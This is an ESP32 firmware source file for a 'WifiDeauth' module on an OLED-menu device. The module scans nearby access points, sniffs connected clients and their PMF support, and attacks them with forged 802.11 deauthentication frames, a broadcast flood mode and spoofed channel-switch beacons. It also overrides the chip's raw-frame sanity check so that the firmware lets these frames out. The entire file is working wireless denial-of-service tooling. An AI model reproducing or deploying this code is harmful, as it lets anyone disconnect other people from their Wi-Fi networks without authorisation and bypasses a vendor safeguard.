#include "wifi_deauth.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
	if (arg == 31337) return 1;
	else return 0;
}

namespace wifi_deauth_mod {

wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
wifi_config_t ap_config;

const uint8_t BROADCAST[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

const uint8_t DEAUTH_TMPL[26] = {
	0xc0, 0x00, 0x3a, 0x01,                // Frame control (Deauth), duration
	0xff, 0xff, 0xff, 0xff, 0xff, 0xff,    // Dest Mac
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00,    // Src Mac
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00,    // BSSID
	0xf0, 0xff,                            // seq/frag number
	0x07, 0x00                             // Reason code 7 = class 3 frame from nonassociated sta
};

uint8_t deauthFrame[26];
uint16_t seqNum = 0x0100;
enum { MAX_APS = 24, MAX_CLIENTS = 16, CLIENT_TTL_MS = 30000 };

struct Ap {
	uint8_t bssid[6];
	uint8_t channel;
	char ssid[33];
	wifi_auth_mode_t auth;
};

struct Client {
	uint8_t mac[6];
	int8_t rssi;
	uint8_t pmf;
	uint32_t lastSeen;
	uint16_t hits;
};

Ap aps[MAX_APS];
Client clients[MAX_CLIENTS];

int apCount     = 0;
int apIndex     = 0;
int clientCount = 0;
int sel         = 0;      // 0 = broadcast, sel-1 = clients[sel-1]
uint8_t targetMac[6];

enum Screen { SCR_AP, SCR_LISTEN, SCR_CLIENT, SCR_ATTACK };
Screen screen = SCR_AP;

volatile bool sniffing = false;
bool attacking = false;
uint32_t lastBurst = 0;
volatile uint16_t apEcho = 0;
volatile uint16_t txErr = 0;
volatile uint16_t txErrNoMem = 0;
volatile esp_err_t lastTxErr = ESP_OK;
int mode = 0;
uint8_t curCh = 0;
uint8_t csaFrame[96];
enum { MODE_D7, MODE_D6, MODE_FLOOD, MODE_CSA, MODE_COUNT };
const char* modeName(int m) {
	return m == MODE_D7 ? "deauth r7" : m == MODE_D6 ? "deauth r6" :
	       m == MODE_FLOOD ? "flood" : "CSA";
}
portMUX_TYPE clientMux = portMUX_INITIALIZER_UNLOCKED;

void resetState() {
	cfg = WIFI_INIT_CONFIG_DEFAULT();
	memset(&ap_config, 0, sizeof(ap_config));

	memcpy(deauthFrame, DEAUTH_TMPL, sizeof(deauthFrame));
	seqNum = 0x0100;
	memset(csaFrame, 0, sizeof(csaFrame));

	memset(aps, 0, sizeof(aps));
	memset(clients, 0, sizeof(clients));
	memset(targetMac, 0, sizeof(targetMac));
	apCount = 0;
	apIndex = 0;
	clientCount = 0;
	sel = 0;

	screen = SCR_AP;
	mode = MODE_D7;
	sniffing = false;
	attacking = false;
	lastBurst = 0;
	apEcho = 0;
	txErr = 0;
	txErrNoMem = 0;
	lastTxErr = ESP_OK;
	curCh = 0;
}

const char* auth_name(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN:            return "OPEN";
    case WIFI_AUTH_WEP:             return "WEP";
    case WIFI_AUTH_WPA_PSK:         return "WPA";
    case WIFI_AUTH_WPA2_PSK:        return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK:        return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/WPA3";
    default:                        return "OTHER";
  }
}

void macStr(char* out, const uint8_t* m) {
	sprintf(out, "%02x:%02x:%02x:%02x:%02x:%02x", m[0], m[1], m[2], m[3], m[4], m[5]);
}

// 0 = no PMF, 1 = capable, 2 = required (from the client's RSN IE)
uint8_t pmfFromRsn(const uint8_t* ies, int len) {
	int i = 0;
	while (i + 2 <= len) {
		uint8_t id = ies[i], l = ies[i + 1];
		if (i + 2 + l > len) break;
		if (id == 48) {
			const uint8_t* p = ies + i + 2;
			int off = 6;                                  // version + group cipher
			if (off + 2 > l) break;
			off += 2 + 4 * (p[6] | (p[7] << 8));          // skip pairwise list
			if (off + 2 > l) break;
			off += 2 + 4 * (p[off] | (p[off + 1] << 8));  // skip AKM list
			if (off + 2 > l) break;
			if (p[off] & 0x40) return 2;
			if (p[off] & 0x80) return 1;
			return 0;
		}
		i += 2 + l;
	}
	return 0;
}

void changeChannel(int ch) {
	if (ch == curCh) return;
	esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
	curCh = ch;
	delay(1);
}

bool txRaw(const uint8_t* f, int len) {
	esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, f, len, false);
	if (err == ESP_OK) return true;
	lastTxErr = err;
	if (err == ESP_ERR_NO_MEM) {
		txErrNoMem++;
		vTaskDelay(pdMS_TO_TICKS(2));
		err = esp_wifi_80211_tx(WIFI_IF_AP, f, len, false);
		if (err == ESP_OK) return true;
		lastTxErr = err;
	}
	txErr++;
	return false;
}

void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
	if (!sniffing || !apCount) return;

	const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
	const uint8_t* f = pkt->payload;

	uint16_t fc      = f[0] | (f[1] << 8);
	uint8_t  ftype   = (fc >> 2) & 0x03;
	uint8_t  subtype = (fc >> 4) & 0x0f;

	if (ftype == 0) {
		if (subtype != 0x00 && subtype != 0x02 &&
		    subtype != 0x0b && subtype != 0x0c) return;
	} else if (ftype != 2) {
		return;
	}

	const uint8_t* a1 = f + 4;
	const uint8_t* a2 = f + 10;
	const uint8_t* bssid = aps[apIndex].bssid;
	const uint8_t* sta = nullptr;

	if (memcmp(a1, bssid, 6) == 0 && !(a2[0] & 0x01))      sta = a2;
	else if (memcmp(a2, bssid, 6) == 0 && !(a1[0] & 0x01)) sta = a1;
	else return;
	if (memcmp(sta, bssid, 6) == 0) return;

	// did the AP echo our forged kick back to the client?
	if (ftype == 0 && subtype == 0x0c && !(targetMac[0] & 0x01) &&
		memcmp(a1, targetMac, 6) == 0 && memcmp(a2, bssid, 6) == 0 &&
		pkt->rx_ctrl.rssi > -85) {
		apEcho++;
	}

	uint32_t now = millis();

	portENTER_CRITICAL(&clientMux);
	int slot = -1;
	for (int i = 0; i < clientCount; i++)
		if (memcmp(clients[i].mac, sta, 6) == 0) { slot = i; break; }

	if (slot < 0) {
		if (clientCount >= MAX_CLIENTS) {
			slot = 0;
			for (int i = 1; i < clientCount; i++)
				if (clients[i].lastSeen < clients[slot].lastSeen) slot = i;
		} else slot = clientCount++;
		memcpy(clients[slot].mac, sta, 6);
		clients[slot].hits = 0;
		clients[slot].pmf  = 0;
	}
	clients[slot].rssi     = pkt->rx_ctrl.rssi;
	clients[slot].lastSeen = now;
	if (clients[slot].hits < 0xffff) clients[slot].hits++;

	if (ftype == 0 && (subtype == 0x00 || subtype == 0x02)) {
		int bodyLen = (int)pkt->rx_ctrl.sig_len - 28 - 4;
		if (bodyLen > 0 && (size_t)(28 + bodyLen) <= sizeof(pkt->payload))
			clients[slot].pmf = pmfFromRsn(f + 28, bodyLen);
	}
	portEXIT_CRITICAL(&clientMux);
}

void startWiFiAttack(uint8_t ch) {
	ap_config.ap.ssid_hidden =     1;
	ap_config.ap.beacon_interval = 10000;
	ap_config.ap.ssid_len =        0;
	esp_wifi_init(&cfg);
	esp_wifi_set_storage(WIFI_STORAGE_RAM);
	esp_wifi_set_mode(WIFI_MODE_AP);
	esp_wifi_set_config(WIFI_IF_AP, &ap_config);
	esp_wifi_start();
	changeChannel(ch);
	esp_wifi_set_max_tx_power(82);
	wifi_promiscuous_filter_t filt = {
		.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA
	};
	esp_wifi_set_promiscuous_filter(&filt);
	esp_wifi_set_promiscuous_rx_cb(snifferCb);
	esp_wifi_set_promiscuous(true);
}

void stamp() {
	seqNum = (seqNum + 1) & 0x0fff;
	deauthFrame[22] = seqNum & 0xff;
	deauthFrame[23] = (seqNum >> 8) & 0x0f;
}

void sendDeauthToClient(const uint8_t *bssid, const uint8_t *sta, uint8_t ch) {
	memcpy(&deauthFrame[4],  sta,   6);
	memcpy(&deauthFrame[10], bssid, 6);
	memcpy(&deauthFrame[16], bssid, 6);
	stamp();
	for (int i=0; i<3; i++)
		txRaw(deauthFrame, 26);
}

void sendDeauthToAp(const uint8_t *bssid, const uint8_t *sta, uint8_t ch) {
	memcpy(&deauthFrame[4],  bssid, 6);
	memcpy(&deauthFrame[10], sta,   6);
	memcpy(&deauthFrame[16], bssid,   6);
	stamp();
	txRaw(deauthFrame, 26);
}

int buildBeacon(const Ap& ap, uint8_t onCh, uint8_t csaTo) {
	int i = 0;
	csaFrame[i++] = 0x80; csaFrame[i++] = 0x00;          // beacon
	csaFrame[i++] = 0x00; csaFrame[i++] = 0x00;
	memcpy(&csaFrame[i], BROADCAST, 6); i += 6;
	memcpy(&csaFrame[i], ap.bssid, 6);  i += 6;
	memcpy(&csaFrame[i], ap.bssid, 6);  i += 6;
	csaFrame[i++] = 0x00; csaFrame[i++] = 0x00;
	memset(&csaFrame[i], 0, 8); i += 8;                  // timestamp
	csaFrame[i++] = 0x64; csaFrame[i++] = 0x00;          // beacon interval
	csaFrame[i++] = 0x01; csaFrame[i++] = 0x04;          // capab: ESS
	int sl = strlen(ap.ssid);
	csaFrame[i++] = 0; csaFrame[i++] = sl;
	memcpy(&csaFrame[i], ap.ssid, sl); i += sl;
	csaFrame[i++] = 1; csaFrame[i++] = 4;                // supported rates
	csaFrame[i++] = 0x82; csaFrame[i++] = 0x84;
	csaFrame[i++] = 0x8b; csaFrame[i++] = 0x96;
	csaFrame[i++] = 3; csaFrame[i++] = 1; csaFrame[i++] = onCh;   // DS param
	if (csaTo) {                                         // optional CSA
		csaFrame[i++] = 37; csaFrame[i++] = 3;
		csaFrame[i++] = 1; csaFrame[i++] = csaTo; csaFrame[i++] = 0;
	}
	return i;
}

uint8_t decoyCh(const Ap& ap) { return ap.channel < 7 ? 13 : 1; }

void sendCsa(const Ap& ap) {
	uint8_t decoy = decoyCh(ap);
	changeChannel(ap.channel);
	int len = buildBeacon(ap, ap.channel, decoy);
	for (int i = 0; i < 3; i++) txRaw(csaFrame, len);
	changeChannel(decoy);
	len = buildBeacon(ap, decoy, 0);
	for (int i = 0; i < 3; i++) txRaw(csaFrame, len);
}

void begin(Adafruit_SSD1306 &display){
	resetState();
	display.clearDisplay();
	display.setTextSize(1);
	display.setTextColor(SSD1306_WHITE);
	display.setCursor(0, 0);
	display.println("WifiDeauth");
	display.println("Scanning network...");
	display.display();
	WiFi.mode(WIFI_STA);
	WiFi.disconnect();
	delay(100);
	int n = WiFi.scanNetworks(false, true);
	for (int i=0; i<n && apCount<MAX_APS; i++){
		memcpy(aps[apCount].bssid, WiFi.BSSID(i), 6);
		aps[apCount].channel = WiFi.channel(i);
		strlcpy(aps[apCount].ssid, WiFi.SSID(i).c_str(), sizeof(aps[apCount].ssid));
		aps[apCount].auth = WiFi.encryptionType(i);
		apCount++;
	}
	WiFi.scanDelete();
	if (apCount) startWiFiAttack(aps[0].channel);
}
void tick(Adafruit_SSD1306 &display, int delta, bool enter){
	uint32_t now = millis();
	portENTER_CRITICAL(&clientMux);
	for (int i = 0; i < clientCount; ) {
		if (now - clients[i].lastSeen > CLIENT_TTL_MS) {
			clients[i] = clients[--clientCount];
			if (sel > clientCount) sel = clientCount;
		} else i++;
	}
	portEXIT_CRITICAL(&clientMux);

	display.clearDisplay();
	display.setCursor(0, 0);
	display.setTextSize(1);
	display.setTextColor(SSD1306_WHITE);
	if (!apCount) {
		display.printf("AP count : 0");
		display.display();
		return;
	}
	char mac[18];
	switch (screen) {
	case SCR_AP:
		if (delta != 0)
			apIndex = ((apIndex + delta) % apCount + apCount) % apCount;
		display.printf("%d/%d\n\n%s\nCH: %02d | %s\n%s\n\n",
			apIndex + 1, apCount,
			aps[apIndex].ssid[0] ? aps[apIndex].ssid : "<hidden>",
			aps[apIndex].channel, auth_name(aps[apIndex].auth),
			aps[apIndex].auth == WIFI_AUTH_WPA3_PSK ? "PMF forced" :
			aps[apIndex].auth == WIFI_AUTH_WPA2_WPA3_PSK ? "PMF possible" : "");
		display.setTextColor(SSD1306_BLACK, SSD1306_WHITE);
		display.printf(" LISTEN ");
		display.setTextColor(SSD1306_WHITE, SSD1306_BLACK);
		if (enter) {
			clientCount = 0;
			sel = 0;
			apEcho = 0;
			changeChannel(aps[apIndex].channel);
			sniffing = true;
			screen = SCR_LISTEN;
		}
		break;

	case SCR_LISTEN:
		display.printf("Listening\n%s\nCH %02d\nClients: %d\n\n\n",
			aps[apIndex].ssid[0] ? aps[apIndex].ssid : "<hidden>",
			aps[apIndex].channel, clientCount);
		display.setTextColor(SSD1306_BLACK, SSD1306_WHITE);
		display.printf(" PICK ");
		display.setTextColor(SSD1306_WHITE, SSD1306_BLACK);
		if (enter) { sniffing = false; screen = SCR_CLIENT; }
		break;

	case SCR_CLIENT: {
		int total = clientCount + 1;
		if (delta != 0) sel = ((sel + delta) % total + total) % total;

		if (sel == 0) {
			display.println("> BROADCAST");
		} else {
			macStr(mac, clients[sel - 1].mac);
			display.printf("> %s\n%d dBm %s", mac, clients[sel - 1].rssi,
				clients[sel - 1].pmf == 2 ? "PMF!" :
				clients[sel - 1].pmf == 1 ? "PMF?" : "");
		}
		display.printf("\n%d/%d  CH %02d\n\n",
			sel, clientCount, aps[apIndex].channel);
		display.setTextColor(SSD1306_BLACK, SSD1306_WHITE);
		display.printf(" ATTACK ");
		display.setTextColor(SSD1306_WHITE, SSD1306_BLACK);

		if (enter) {
			if (sel == 0) memcpy(targetMac, BROADCAST, 6);
			else memcpy(targetMac, clients[sel - 1].mac, 6);
			apEcho = 0;
			sniffing = true;
			attacking = true;
			lastBurst = 0;
			screen = SCR_ATTACK;
		}
		break;
	}

	case SCR_ATTACK: {
		uint8_t pmf = 0;
		portENTER_CRITICAL(&clientMux);
		for (int i = 0; i < clientCount; i++)
			if (memcmp(clients[i].mac, targetMac, 6) == 0) { pmf = clients[i].pmf; break; }
		portEXIT_CRITICAL(&clientMux);

		if (delta != 0) mode = ((mode + delta) % MODE_COUNT + MODE_COUNT) % MODE_COUNT;
		int reps = mode == MODE_FLOOD ? 4 : ((pmf || (targetMac[0] & 1)) ? 6 : 3);
		uint32_t iv = mode == MODE_FLOOD ? 40 : mode == MODE_CSA ? 60 : pmf ? 120 : 250;

		macStr(mac, targetMac);
		display.printf("%s\n%s CH %02d\necho %u err %u (m:%u e:0x%x)\n%s\n\n",
			mac, attacking ? ">>>" : "...", aps[apIndex].channel,
			apEcho, txErr, txErrNoMem, (unsigned)lastTxErr, modeName(mode));
		display.setTextColor(SSD1306_BLACK, SSD1306_WHITE);
		display.printf(" %s ", attacking ? "PAUSE" : "RESUME");
		display.setTextColor(SSD1306_WHITE, SSD1306_BLACK);

		if (enter) attacking = !attacking;

		if (attacking && now - lastBurst >= iv) {
			lastBurst = now;
			changeChannel(aps[apIndex].channel);
			deauthFrame[24] = (mode == MODE_D6) ? 6 : 7;
			if (mode == MODE_CSA) {
				sendCsa(aps[apIndex]);
			} else {
				for (int i = 0; i < reps; i++)
					sendDeauthToClient(aps[apIndex].bssid, targetMac, aps[apIndex].channel);
				if (mode != MODE_FLOOD)
					sendDeauthToAp(aps[apIndex].bssid, targetMac, aps[apIndex].channel);
			}
		}
		break;
	}
	}
	display.display();
}

void end(){
	sniffing = false;
	attacking = false;
  esp_wifi_set_promiscuous(false);
	WiFi.scanDelete();
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
	resetState();
}

const Module wifi_deauth = {
	"WifiDeauth",
	&::wifi_deauth,
	wifi_deauth_mod::begin,
	wifi_deauth_mod::tick,
	wifi_deauth_mod::end
};
}
